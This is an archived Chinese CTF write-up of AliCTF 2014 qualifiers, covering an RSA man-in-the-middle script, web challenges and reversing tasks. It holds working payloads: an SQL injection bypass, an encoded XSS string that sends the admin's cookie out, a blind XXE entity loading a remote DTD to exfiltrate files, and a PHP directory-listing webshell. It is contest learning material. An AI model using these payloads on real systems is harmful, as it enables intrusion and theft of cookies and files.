---
title: '[CTF]AliCTF-Quals-2014-L-WriteUp'
author: le4f
blog_name: Sword Soul
blog_url: https://le4f.net/
source_url: https://le4f.net/post/writeup/-ctf-alictf-quals-2014-l-writeup
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: '::L Team:: 前期判断不同的UA和URL,统计请求次数找到一个奇怪的access4.jsp,提交不对,正常是aspx,又grep了下是否有php,发现有php记录,剔除bot,发现plus的shell:config1.php
  要计算和,写了个简单的脚本 连接服务器,观察到双方通信内容（均按2或1进行直接转发):...'
license: 版权归原作者所有
content_hash: sha256:bfca296e7eae60658fd35b215a3de4cd4e5cdaedad0799c57fe02a085c68fb48
---

> **原文标题**：[CTF]AliCTF-Quals-2014-L-WriteUp
> **作者 / 博客**：le4f（[Sword Soul](https://le4f.net/)）
> **原文链接**：<https://le4f.net/post/writeup/-ctf-alictf-quals-2014-l-writeup>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

::L Team::

---

#### 0x00 Trend

![img](./images/01.webp)

#### 0x01 BigData

##### BigData-100

> 一名员工通过内网web服务入侵了某台服务器，植入了webshell。
>  现在需根据该台服务器的web访问日志确认webshell事件id行数并取和。
>  例如日志中有问题的事件id行数分别为 1、3、19，那么flag即为 23 。
>  题目下载地址：点击下载

前期判断不同的UA和URL,统计请求次数找到一个奇怪的access4.jsp,提交不对,正常是aspx,又grep了下是否有php,发现有php记录,剔除bot,发现plus的shell:config1.php

![img](./images/02.webp)

要计算和,写了个简单的脚本

```
a=0
while read var
do
     a=`expr $a + $var`
done
echo $a
```

![img](./images/03.webp)

---

##### BigData-200

> Alice和Bob通过一台代理服务器使用某种协议进行通信，而黑客Mallory攻击了这台服务器，Mallory可以截取到所有Alice和Bob发送的消息。
>  Mallory截取某一方发送的消息后，他可把消息直接转发给另一方，也可以伪造一条消息发给另一方。
> 听说最近Alice会向Bob汇一笔钱，可是Alice并不知道Bob的银行账号，所以Alice决定通过代理服务器询问Bob。Mallory产生了邪恶的想法，他希望Alice把钱都汇到他的银行账号mallory@mallory.com上。
> wiki链接Mallory正要凑钱去参加AliCTF，你能帮帮他么？
>  connect data200.alictf.com 30000
>  hint: wiki链接

连接服务器,观察到双方通信内容（均按2或1进行直接转发):

```
Alice said: Hey,Bob!
Bob said: Yes
Alice said: Let's encrypt with rsa,my public key is (11316499 , 65537)
Bob said: OK,my public key is (9204067 , 65537)
```

接着就是被加密的信息,继续转发两次后gameover退出.
从观察到的通信内容可以得知:

> 1、双方使用了RSA来加密通信内容
>
> 2、双方使用的RSA公钥的N很小，可以被分解，从而得到私钥

破解出双方的RSA私钥可以得到后续通信内容:

```
Alice said: What's your account?
Bob said: My account is bob@bob.com
```

根据题目意思,替换了Bob的邮箱为mallory@mallory.com(这里吐槽下大小写敏感)然后用Alice公钥加密后发回去.

原本以为可以拿key走人了,结果又收到一段来自Alice的新信息,拿刚才破解出的Bob私钥解密后得到:

```
Alice said: Let's encrypt with rsa,my public key is (8965793 , 65537)
```

看起来发生了新一轮的公钥交换,于是按2转发,结果直接gameover.

尝试后发现这里只有按4修改后转发才行,把第一轮收到的公钥交换信息发回去吧,信息操作过程如下:

```
Alice said: Let's encrypt with rsa,my public key is ( 8965793 , 65537 )  (drop by mallory)
Mallory said: Let's encrypt with rsa,my public key is ( 12137569 , 65537 )
Bob said: OK,my public key is ( 11316499 , 65537 )  (drop by mallory)
Mallory said: OK,my public key is ( 11316499 , 65537 )
```

接着拿新交换的公钥解出新私钥,再解出接下来的明文:

```
Alice said: What's your account?
Bob said: My account is bob@bob.com
```

于是用老方法替换邮箱,本以为这下可以拿key了,结果又出来一个新的公钥交换过程...

总结下得到的信息,可以推测出协议流程大概是这样的:

![img](./images/04.webp)

...

可以推测协议结束后应该会产生包含flag信息的内容.

每轮公钥交换大致如下,这是第二轮到第三轮的密钥交换

![img](./images/05.webp)

因此可以设计出能够攻破该协议的MITM攻击.

攻击过程通项为

![img](./images/06.webp)

根据攻击过程写出攻击脚本,逐步试验公钥交换轮数N的大小,最后可以知道N=50,flag在其后以明文消息的方式给出

脚本如下:

```
import socket
import math
from string import *

def exeuclid(a,b):
    if b == 0:
        return 1 , 0 , a;
    else:
        x,y,q = exeuclid(b,a%b);
        x,y = y,(x-a/b*y);
        return x,y,q;

def getpq(x):
    for i in xrange(2, int(math.sqrt(x))+1):
        if x % i == 0:
            return i, x/i

def getprikey(e,n):
    p, q=getpq(n)
    d,x,y=exeuclid(e,(p-1)*(q-1))
    if d<0:
        d=(p-1)*(q-1)+d
    return d, n

def decrypt(c,d,n):
    m=pow(c,d,n)
    return m

def encrypt(m,e,n):
    c=pow(m,e,n)
    return c

def reciveanddecrypt(key=()):
    s = sock.recv(1024)
    s = split(s,'\n')[2]
    s = s[5:len(s)-3]
    cl = s.split(',')
    s1=''
    for x in cl:
        if key == ():
            s1 = s1 + chr(int(x))
        else:
            s1 = s1 + chr(decrypt(int(x),key[0],key[1]))
    return s1

def encryptandsend(msg,n):
    s1='Start'
    for x in msg:
        s1 = s1+str(encrypt(ord(x),65537,n))+','
    s1=s1[:len(s1)-1]+'End'
    sock.send(s1)
    print 'Mallory said:', msg
    return 0

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('data200.alictf.com', 30000))

#--init--

s = sock.recv(1024)
s = split(s,'\n')[8]
s = s[5:len(s)-3]
cl = s.split(',')
s1=''
for x in cl:
    s1 = s1 + chr(int(x))
print 'Alice said:', s1
sock.send('2')
s = sock.recv(1024)
s = split(s,'\n')[2]
s = s[5:len(s)-3]
cl = s.split(',')
s1=''
for x in cl:
    s1 = s1 + chr(int(x))
print 'Bob said:', s1
sock.send('1')

#first rsa key exchange

print 'No. ', 1,' RSA public key exchange'
s1 = reciveanddecrypt()
print 'Alice said:', s1
s1_bak = s1[:]                      #preserve Alice's first rsa key message for later use
s1 = s1[41:len(s1)-2]
n1=int(split(s1,',')[0])
prikey1=getprikey(65537,n1)         #calculate Alice's private key
sock.send('2')                      #send it to Bob

s2 = reciveanddecrypt()
print 'Bob said:', s2
s2_bak = s2[:]                      #preserve Bob's first rsa key message for later use
s2 = s2[21:len(s2)-2]
n2=int(split(s2,',')[0])
prikey2=getprikey(65537,n2)         #preserve Bob's first rsa key message for later use
sock.send('1')                      #send it to Alice

s1 = reciveanddecrypt(prikey2)
print 'Alice said:', s1
sock.send('2')

s1 = reciveanddecrypt(prikey1)
print 'Bob said:', s1,' (drop by mallory)'

msg='My account is mallory@mallory.com' #mallory@mallory.com
sock.send('3')
encryptandsend(msg,n1)

nn1 = n1
nn2 = n2
for i in xrange(49):
    #second and another rsa key exchange
    print 'No. ', i+2,' RSA public exchange'
    s1 = reciveanddecrypt(prikey2)
    print 'Alice said:', s1,' (drop by mallory)'
    sock.send('4')                      #send Alice's old public key to Bob
    encryptandsend(s1_bak,nn2)          #use Bob's old public key to encrypt

    s2 = reciveanddecrypt(prikey1)
    print 'Bob said:', s2,' (drop by mallory)'
    sock.send('3')                      #send Bob's old public key to Alice
    encryptandsend(s2_bak,nn1)          #use Alice's old public key to encrypt

    s1 = s1[41:len(s1)-2]
    nn1=int(split(s1,',')[0])
    nprikey1=getprikey(65537,nn1)       #calculate Alice's new private key
    s2 = s2[21:len(s2)-2]
    nn2=int(split(s2,',')[0])
    nprikey2=getprikey(65537,nn2)       #calculate Bob's new private key

    s1 = reciveanddecrypt(prikey2)      #use Alice's old private key to decrypt
    print 'Alice said:', s1,' (drop by mallory)'
    sock.send('4')
    encryptandsend(s1,nn2)              #use Bob's new public key to encrypt

    s1 = reciveanddecrypt(prikey1)      #use Bob's old private key to decrypt
    print 'Bob said:', s1,' (drop by mallory)'
    msg='My account is mallory@mallory.com' #mallory@mallory.com
    sock.send('3')
    encryptandsend(msg,nn1)             #use Alice's new public key to encrypt

print sock.recv(1024)
sock.close()
```

ps:事实上,还存在着其他攻击方式,如先生成一个公-私钥对,在第一轮公钥交换的时候即以自己的公钥去替换二者的公钥,就可以省去破解私钥以观察二者通信流量过程.可惜的是,由于题目程序的限制,若在第一轮公钥交换的时候使用3和4来替换流量,则会直接gameover.

---

#### 0x02 WEB-A

##### WebA-100

> 从登录开始吧
> hint：手注帝在哪里？
> http://web100a.alictf.com/fbdd6257b154b33dc977839c3cde7d79.php

Youtube提示,打开看到绕过依靠

```
' '-0||' ' AND pass=xxx
```

群里又说不超过10位的普通万能密码,试了下这样bypass了

```
' || 1=1 ||'
```

![img](./images/07.webp)

---

##### WebA-200

> Casper写了一个xss内联事件的防御脚本，你能绕过他发送给管理员获取管理员的cookie吗？
>  http://web200a.alictf.com/9ad626cab2d2d7309626e1a1ec9c1c41.php

```
function hookEvent(onevent) {
document.addEventListener(onevent.substr(2), function(e) {
var element = e.target;
var flags = element['_flag'];
if (!flags) {
flags = element['_flag'] = {};
}
if (typeof flags[onevent] != 'undefined') {
return;
}
flags[onevent] = true;
if (element.nodeType != Node.ELEMENT_NODE) {
return;
}
var code = element.getAttribute(onevent);
if (code && chkxss(code)) {
console.log("xss");
element[onevent] = null;
}
}, true);
}
function chkxss(code){
try{
decodecode = decodeURIComponent(code);
}catch(e){
decodecode = code;
}
var xsses = ["fromCharCode","join","concat","slice","substr","match","split","escape","encodeURI","replace","\\","eval","setTimeout","setInterval","getScript","constructor","erHTML","Attribute","unction","execScript","with","setImmediate","createElement","write","name","referer","cookie","location","click"];
for(i=0;i<xsses.length;i++){
if(decodecode.indexOf(xsses[i])>-1){
return true;
}
}
if(/(&&)|;|,|\[/.test(decodecode)&&decodecode.indexOf("+")>-1){
return true;
}
if((decodecode.indexOf("URL")>-1||decodecode.indexOf("hash"))>-1&&location.href.indexOf("#")>-1){
return true;
}
if(code.length>150){
return true;
}
if(decodecode.indexOf('open')>-1||/\Wsrc\W/.test(decodecode)){
return true;
}
return false;
}
for (var k in document) {
if (/^on/.test(k)) {
hookEvent(k);
}
}
```

一个前端过滤器,搜索可以看到类似的Demo.基于黑名单过滤,可以绕过.代码中并没有拦截decodeURIComponent,可以编码绕过.
之前有个try语句：

```
try{
decodecode = decodeURIComponent(code);
}catch(e){
decodecode = code;
}
```

传入code被解码一次.对其二次编码即可绕过,也可code中加入%xx等不可解码字符,使decodeURIComponent出错,catch处理不进行urldecode.

对eval也使用decodeURIComponent,在全局的函数默认是window成员,可用

```
window[decodeURIComponent('%65val')]()
```

绕过过滤

![img](./images/08.webp)

将其再次URL编码访问收到Cookie.

```
web200aflag=ALICTF{b6daff2073c78dabe09f22ac33f53823}
```

这里有个小插曲,提交后xss收信得到flag提交错误,这时自己本地测试发现自己客户端莫名其妙多出一个web200aflag,得知题目此时修改过,之后再次收信得到新flag.

---

##### WebA-300

> 就是让你看不见
> http://web300a.alictf.com/48f70e5ec569b7dec86bf9e35212c7f2.php

开始感觉是XXE,回博客温习了下,试了一些Payload都没反应,无解.

后来搜下Blind XXE,看到Black-Hat 13年有个Report,后搜索到这个博客

![img](./images/09.webp)

又得到Wooyun上鲜果网的一个实现,测试

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM    "http://xxx/xxe/flag.xml">
%remote;
]>
```

看到日志了,用file://读不到文件,以php://filter读,请求写的一个log.php

```
<?php
$log=$_GET['c'];
file_put_contents('233.txt',$log);
?>
```

![img](./images/10.webp)

解码得到flag

---

##### WebA-400

> Casper刚学了点黑客技术，就想找个站点练练手，发现一个页面好奇怪，你能帮他一探究竟嘛？
>  hint：看看目录有啥？
>  不光要看目录有什么，想要更多信息也要多看看Github哦。
>  请按照x64的方式去思考做题。
>  http://web400a.alictf.com/f3f4d762e85fa426dd926629bff7788b.php

请求页面抓包,可以看到Upload表单

```
<form action="http://web400a.alictf.com/f3f4d762e85fa426dd926629bff7788b.php" method="post"enctype="multipart/form-data">
<label for="file">hi</label><br />
<input type="file" name="file" id="file">
<input type="submit" name="submit" value="Submit">
</form>
```

随便上传一个文件,问是否存在这个文件,并给出地址(当前时间:年月日时分秒)如20140921154012.php,当然手工请求是404了,猜想可能上传后被删掉,测试脚本一直检查果然是这样.

使用Burp开Instruder持续发包请求,然后写脚本查看返回:

```
#!/usr/bin/python

import time
import requests

while 1:
    url = "http://web400a.alictf.com/upload/upload/"
    now = time.strftime('%Y%m%d%H%M%S',time.localtime(time.time()))
    url = url + str(now) + ".php"
    res = requests.get(url)
    print res.status_code
    if res.status_code == 200:
        print res.text
    time.sleep(0.3)
```

读取到题目页面内容

![img](./images/11.webp)

```
<? php
header("Location:http://security.alibaba.com");
if($_FILES["file"]["error"] > 0){
echo "Error: " . $_FILES["file"]["error"] . "<br>";
}else{
$name = date('YmdHis');
$uploaddir = '/home/wwwroot/default/upload/upload/';
$uploadfile = $uploaddir . $name . '.php';
if(move_uploaded_file($_FILES["file"]["tmp_name"], $uploadfile)){
    echo "upload/upload/". $name . ".php file Exist?";
}else{
echo "";
}
sleep(3);
#   unlink($uploadfile);
}
?>
\<!--
@author:nidongde
\-->
<form action="f3f4d762e85fa426dd926629bff7788b.php" method="post"enctype="multipart/form-data">
<label for="file">hi</label><br />
<input type="file" name="file" id="file">
<input type="submit" name="submit" value="Submit">
</form>
```

LNMP环境,读到PHP.ini,禁用很多函数,不过可以列目录读文件就够了,读文件用readfile,列目录用

```
<?php $dir = opendir('./../');while (($file = readdir($dir)) !== false){ echo  $file.'<br />';}closedir($dir);?>
```

在上一层upload目录读到别家孩子的shell,以及持续删文件的lalala.py脚本,连上shell在网站根目录下载到一个压缩包,根据时间判断不是熊孩子在作怪

![img](./images/12.webp)

下载后解压又需要密码,试了几个无果就放一边了,第二天看到Hint,说目录以及Github,正好web400b的日志里有很多目录,对比尝试后找到这个奇葩账号

![img](./images/13.webp)

以为是key,提交为错,想起是解压密码,解压文件,得到一个index.php源码和.DS_Store.(出题人压缩软件一定没设置好...建议你使用BetterZip ;)

```
<?php
    foreach($_REQUEST as $key => $value){
        if(eregi('^(_COOKIE|GLOBALS|_GET)', $key) || strlen($key) <= 0){
            exit('error');
        }else{
            foreach(Array('_GET', '_POST', '_COOKIE') as $_REQUEST){
                var_dump($key);
                foreach($$_REQUEST as $key => $value){
                var_dump($value);
                    $value['alibaba']['security'] = (int)$value['alibaba']['security'];
                    echo $value['alibaba']['security'];
                    echo $key;
                    if($key == '_POST' && ~$value['alibaba']['security'] == -2347230984235 && strlen($value['alibaba']['security']) >= 0){
                        find_flag($value['alibaba']['security']);
                    }else{
                        exit('error');
                    }
                }
            }
        }
    }
    function find_flag(){
    $key = 'FLAG';
        echo $key;
    }
?>
\<html>
    <body>
        <!-- http://web400b.alictf.com/alibaba_CTF_security/-->
    </body>
\</html>
```

首先可以知道是通过POST请求,加入以下代码测试输出,

```
    foreach(Array('_GET', '_POST', '_COOKIE') as $_REQUEST){
    var_dump($key);
        foreach($$_REQUEST as $key => $value){
            var_dump($value);
```

在POST参数为_POST[alibaba][security]=xxx时可以正确赋值并满足$key == '_POST' && strlen($value['alibaba']['security']) >= 0

之后便要通过~$value['alibaba']['security'] == -2347230984235

int型在32位机器上最大为-2116126678~2147483647,肯定有绕过思路,想法是==比较过程中,左右两边类型不同会将右边的float型转换为int型,与左边的int型比较,这样可能可以Bypass,刚要测试,看到群消息说切换为64位,就赶紧秒了...

![img](./images/14.webp)

接着试了一下刚刚的想法,还是没通过.坐等官方的Wannabe.

---

##### WebA-500

> 最喜欢你们这些跨站师
>  http://web500a.alictf.com/e936a8a8ff906c8f057ed84bf4332585.php

```
Function("‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‍‌‍‌‌‌‍‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‍‌‍‍‌‌‍‍‌‍‌‍‌‌‍‍‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‍‍‌‌‍‍‌‍‍‍‌‌‍‍‌‍‌‍‌‌‌‌‍‍‍‍‌‍‍‌‌‌‌‍‌‌‍‍‌‌‍‍‍‌‍‌‍‍‍‍‍‌‍‍‍‌‍‍‌‌‍‌‍‍‍‍‌‌‍‍‌‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‍‍‌‍‍‌‌‍‍‍‍‌‍‌‌‍‍‍‌‍‍‌‌‍‍‍‍‌‍‍‌‍‍‍‌‍‍‍‌‍‌‍‍‌‍‍‌‌‌‌‍‌‍‍‌‌‌‌‍‌‍‍‌‍‌‌‍‌‍‍‌‌‍‍‍‌‍‍‌‍‍‌‌‍‍‍‌‍‍‌‌‍‍‍‌‍‌‍‍‍‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‍‌‍‌‌‌‍‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‍‌‍‍‌‌‍‍‌‍‌‍‌‌‍‍‌‌‍‍‍‌‌‌‌‍‌‍‍‌‍‍‍‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‌‍‍‍‌‌‌‍‌‍‍‍‌‌‌‍‍‍‍‍‍‌‌‌‍‌‍‍‍‌‍‌‌‌‌‍‍‌‍‌‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‍‌‍‌‌‌‍‍‌‌‍‍‍‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‍‍‌‌‍‌‌‌‍‌‍‍‍‌‌‍‍‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‍‍‌‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‍‌‍‍‌‍‌‌‌‌‍‍‌‍‍‍‌‍‍‍‌‍‌‍‍‌‍‍‌‌‌‍‌‌".replace(/.{8}/g,function(u){return String.fromCharCode(parseInt(u.replace(/\u200c/g,1).replace(/\u200d/g,0),2))}))();

String.prototype.remove = function(start, length) {
var l = this.slice(0, start);
var r = this.slice(start+length);
return l+r;
}
function xescape(input) {
rawinput = input;
input = input.replace(/<([a-zA-Z])/g, '<_$1');
input = input.toUpperCase();
input = input.remove(2,1);
if(rawinput.length != input.length){input = "";}
return "<h1>"+input+"<h1>";
}
document.write(xescape(''));

<br>请使用chrome做测试，flag在管理员的cookie中<br>
<br>example:php?code=xxxxx<br>
<a href="4a924593e74f6b64d205fe248cefad33.php">url提交</a>
```

首先绕过

```
Function("xxxxx‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‍‌‍‌‌‌‍‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‍‌‍‍‌‌‍‍‌‍‌‍‌‌‍‍‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‍‍‌‌‍‍‌‍‍‍‌‌‍‍‌‍‌‍‌‌‌‌‍‍‍‍‌‍‍‌‌‌‌‍‌‌‍‍‌‌‍‍‍‌‍‌‍‍‍‍‍‌‍‍‍‌‍‍‌‌‍‌‍‍‍‍‌‌‍‍‌‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‍‍‌‍‍‌‌‍‍‍‍‌‍‌‌‍‍‍‌‍‍‌‌‍‍‍‍‌‍‍‌‍‍‍‌‍‍‍‌‍‌‍‍‌‍‍‌‌‌‌‍‌‍‍‌‌‌‌‍‌‍‍‌‍‌‌‍‌‍‍‌‌‍‍‍‌‍‍‌‍‍‌‌‍‍‍‌‍‍‌‌‍‍‍‌‍‌‍‍‍‍‌‌‍‌‌‍‍‍‌‌‍‌‌‌‌‍‌‌‍‍‍‌‌‍‌‌‍‍‍‍‌‍‌‌‌‍‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‍‌‍‍‌‌‍‍‌‍‌‍‌‌‍‍‌‌‍‍‍‌‌‌‌‍‌‍‍‌‍‍‍‌‍‍‌‌‍‌‍‍‍‍‌‌‌‍‌‍‍‍‌‌‌‍‌‍‍‍‌‌‌‍‍‍‍‍‍‌‌‌‍‌‍‍‍‌‍‌‌‌‌‍‍‌‍‌‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‌‌‌‍‍‌‍‌‌‌‍‍‌‌‍‍‍‍‌‍‌‌‍‌‌‍‍‍‌‌‍‌‍‍‌‍‌‌‍‍‍‌‌‍‌‌‌‍‌‍‍‍‌‌‍‍‌‌‍‍‍‌‍‌‌‌‍‍‌‌‍‍‍‌‌‍‌‌‍‌‌‌‌‍‌‌‍‌‌‍‌‍‍‌‍‌‌‌‌‍‍‌‍‍‍‌‍‍‍‌‍‌‍‍‌‍‍‌‌‌‍‌‌".replace(/.{8}/g,function(u){return String.fromCharCode(parseInt(u.replace(/\u200c/g,1).replace(/\u200d/g,0),2))}))();
```

防止跳转,这里xxxxx因为之前的内容没能保存下载(出乱码了:( ),不能复现

![img](./images/15.webp)

函数会检查url最后是否有helloalibaba,在location.hash里加上#helloalibaba即可避免跳转.

xescape函数被官方修改过,如果传入类似a<img,第一步会被变成a<_img,remove(2,1)后删除下划线,长度没有变化,转换成大写部分使用html编码绕过.

payload:

```
http://web500a.alictf.com/e936a8a8ff906c8f057ed84bf4332585.php?code=a<\img src=1 onerror=&#101&#118&#97&#108&#40&#39\\144\\157\\143\\165\\155\\145\\156\\164\\56\\167\\162\\151\\164\\145\\50\\47xxxx和谐xxxx\\75\\150\\164\\164\\160\\72\\57\\57\\170\\163\\163\\141\\156xxxx和谐xxxx\\163\\143\\162\\151\\160\\164\\76\\47\\51&#39)>#helloalibaba
```

url编码后提交收信,得到flag.

---

#### 0x03 Reverse

##### Reverse-100

> ch1.exe会把获取到的信息加密存储到"secret.db"文件中。
> 找出加密的key,加密的key提交服务器即为得分的flag.
> 题目下载地址:点击下载

ch1.exe这个程序会搜集主机信息,OD动态调试
获取本地测试主机信息后会将主机信息和这个字符串进行加密

![img](./images/16.webp)

之后在函数sub_4225e0中进行加密

![img](./images/17.webp)

不过不需要分析加密过程了,字串

```
19dlo*%AO+3i87BaweTw.lc!)61K{9^5
```

就是flag

---

##### Reverse-200

> 逆向分析Ch3.exe，点击Ch3.exe上的button会得倒一个key。
> 程序好像有问题，请修改并给出结果。
> 题目下载地址：点击下载

运行Ch2.exe,同目录下的flag.crypt文件大小会从1kb变为0kb，猜想解题思路要么是程序提供解密函数需要手工定向,要么是逆向算法.

没有找到decrypt函数,猜想是要逆向算法,运行几次后发现同目录下需要有一个flag.txt,于是把flag.crypt文件修改为flag.txt,进入到encrypt函数。

在IDA Pro中定位，观察到有一些干扰指令的存在

![img](./images/18.webp)

用010 editor全部替换为\x90之后,IDA Pro可以显示正常的代码,F5查看反编译情况,分析后发现子函数sub_00401000中包含了加密算法

![img](./images/19.webp)

关键的算法只有这几行

![img](./images/20.webp)

用UltraEdit查看flag.crypt文件,大小为40个字节,结合算法分析,是由20个字节每个字节的高位和低位扩张得来.
还原得到flag

```
a1dlo3i87@vt(#$^~kb25-+8=csm,%*4
```

---

##### Reverse-300

> 逆向分析Ch3.exe，点击Ch3.exe上的button会得倒一个key。
> 程序好像有问题，请修改并给出结果。
> 题目下载地址：点击下载

X64且加了壳,网上找到UPXShell.exe把壳给脱了,在崩溃点向上找，发现一段代码:

![img](./images/21.webp)

很明显,程序显示加载DecryptDll.dll,然后寻找dll中的RSADecrypt函数,最后意图调用它.

但是没有DecryptDll.dll,自然就寻找不到RSADecrypt函数,就会发生一个错误的调用.

找来找去费了好长时间,就试了下是否在程序里面,果段拉进binwalk

![img](./images/22.webp)

提取出来后拉进IDA一看,就导出了RSADecrypt函数

![img](./images/23.webp)

在执行时修改下R8寄存器的值使其指向一块可写内存,调用后flag就会出现在R8寄存器指向的地方.

---

##### Reverse-400

> Casper使用远控木马的控制端生成了一个木马trojan.exe。
>  但Casper发现这个远控木马控制端似乎有一个可疑的下载接口。
>  可以通过木马trojan.exe去调用这个接口下载到控制端的secret.rar文件。
>  让我们来尝识下载控制端的secret.rar文件吧，看看有什么秘密。
>  hint：如果找到下载接口，下载secret.rar不成功，可以试试连接88端口。
>  题目下载地址：点击下载

Reverse400费了好长时间,最后半小时才弄出来.

一开始想的太复杂,想从控制端和木马的通信协议入手,然后再分析控制端和木马对于不同数据的执行情况.结果弄了好久还是没搞太明白...

最后无耐队友建议直接修改sub_405D10函数中的case跳转试下,虽然很早就知道那条路径是处理Secret.rar文件的函数,但一直以为那是下载后的处理流程,而真正下载的流程应该在前面.谁知道竟然真的可以...

![img](./images/24.webp)

修改后得到Secret.rar

解压后是web发给队友,愉快的在最后45分钟收到文件.打开居然是html,看到

```
<?php include "img/aliyun.png" ?>
```

图片有内涵,得到

```
<?php
$terms=array("M", "Z", "]", "p", "\\", "w", "f", "1", "v", "<", "a", "Q", "z", " ", "s", "m", "+", "E", "D", "g", "W", "\"", "q", "y", "T", "V", "n", "S", "X", ")", "9", "C", "P", "r", "&", "\'", "!", "x", "G", ":", "2", "~", "O", "h", "u", "U", "@", ";", "H", "3", "F", "6", "b", "L", ">", "^", ",", ".", "l", "$", "d", "`", "%", "N", "*", "[", "0", "}", "J", "-", "5", "_", "A", "=", "{", "k", "o", "7", "#", "i", "I", "Y", "(", "j", "/", "?", "K", "c", "B", "t", "R", "4", "8", "e", "|");$order=array(59, 71, 73, 13, 13, 35, 10, 20, 81, 76, 10, 28, 63, 12, 1, 28, 11, 76, 68, 50, 30, 11, 24, 7, 63, 45, 20, 23, 68, 87, 0, 24, 72, 70, 28, 48, 19, 12, 0, 7, 5, 37, 0, 24, 88, 87, 0, 24, 72, 12, 28, 48, 19, 66, 63, 50, 5, 49, 42, 25, 37, 91, 63, 24, 90, 87, 93, 18, 87, 66, 28, 18, 45, 37, 28, 48, 19, 66, 63, 50, 5, 49, 42, 25, 37, 91, 63, 24, 90, 87, 93, 18, 87, 40, 28, 18, 17, 5, 42, 25, 37, 91, 0, 12, 25, 87, 0, 24, 72, 91, 28, 48, 19, 49, 11, 25, 37, 91, 63, 75, 68, 87, 42, 24, 60, 87, 93, 18, 87, 5, 28, 48, 19, 66, 63, 50, 5, 49, 42, 25, 37, 91, 63, 24, 90, 87, 42, 24, 60, 87, 63, 18, 58, 87, 93, 18, 0, 37, 28, 48, 19, 66, 0, 25, 37, 91, 63, 24, 90, 87, 42, 24, 60, 87, 0, 24, 72, 91, 28, 48, 19, 40, 42, 25, 5, 70, 42, 50, 5, 70, 63, 7, 37, 91, 63, 83, 68, 87, 42, 24, 60, 87, 93, 18, 11, 66, 28, 18, 81, 7, 28, 48, 19, 7, 0, 7, 37, 91, 63, 18, 43, 87, 93, 18, 81, 70, 28, 18, 17, 37, 0, 50, 37, 91, 63, 83, 63, 87, 93, 18, 11, 66, 28, 18, 87, 70, 28, 48, 19, 7, 63, 50, 5, 70, 42, 25, 37, 91, 63, 75, 1, 87, 0, 24, 72, 70, 80, 58, 66, 3, 86, 27, 88, 77, 80, 38, 25, 40, 81, 20, 5, 76, 81, 15, 50, 12, 1, 24, 81, 66, 28, 40, 90, 58, 81, 40, 30, 75, 1, 27, 19, 75, 28, 7, 88, 32, 45, 7, 90, 52, 80, 58, 5, 37, 0, 18, 58, 87, 63, 24, 50, 87, 0, 24, 17, 5, 28, 48, 19, 40, 63, 7, 37, 91, 63, 18, 90, 87, 63, 12, 58, 87, 93, 18, 45, 66, 28, 18, 17, 37, 63, 58, 5, 7, 0, 25, 37, 91, 63, 18, 90, 87, 63, 12, 58, 87, 93, 18, 45, 66, 28, 48, 19, 49, 63, 58, 5, 37, 0, 18, 58, 87, 93, 18, 0, 7, 28, 48, 19, 40, 11, 7, 37, 91, 63, 66, 50, 87, 93, 18, 1, 31, 28, 18, 75, 49, 28, 48, 19, 49, 0, 50, 37, 91, 63, 18, 90, 87, 63, 12, 58, 87, 93, 18, 45, 66, 28, 18, 75, 49, 28, 48, 19, 12, 0, 25, 37, 91, 0, 12, 50, 87, 93, 18, 11, 37, 28, 48, 19, 7, 63, 50, 5, 70, 63, 7, 37, 91, 63, 75, 63, 87, 93, 18, 81, 70, 28, 48, 19, 40, 0, 58, 5, 70, 63, 7, 37, 91, 63, 83, 68, 87, 42, 24, 60, 87, 93, 18, 11, 66, 28, 48, 19, 66, 0, 25, 5, 91, 0, 7, 37, 91, 63, 18, 43, 87, 93, 18, 81, 70, 28, 18, 17, 37, 0, 50, 5, 70, 42, 25, 37, 91, 63, 18, 90, 87, 63, 12, 58, 87, 93, 18, 45, 66, 28, 48, 19, 40, 0, 7, 37, 91, 63, 75, 1, 87, 0, 24, 72, 70, 80, 58, 66, 3, 86, 24, 14, 19, 6, 11, 73, 73, 35, 47, 59, 71, 71, 73, 35, 68, 38, 63, 8, 1, 38, 45, 30, 81, 15, 50, 12, 1, 24, 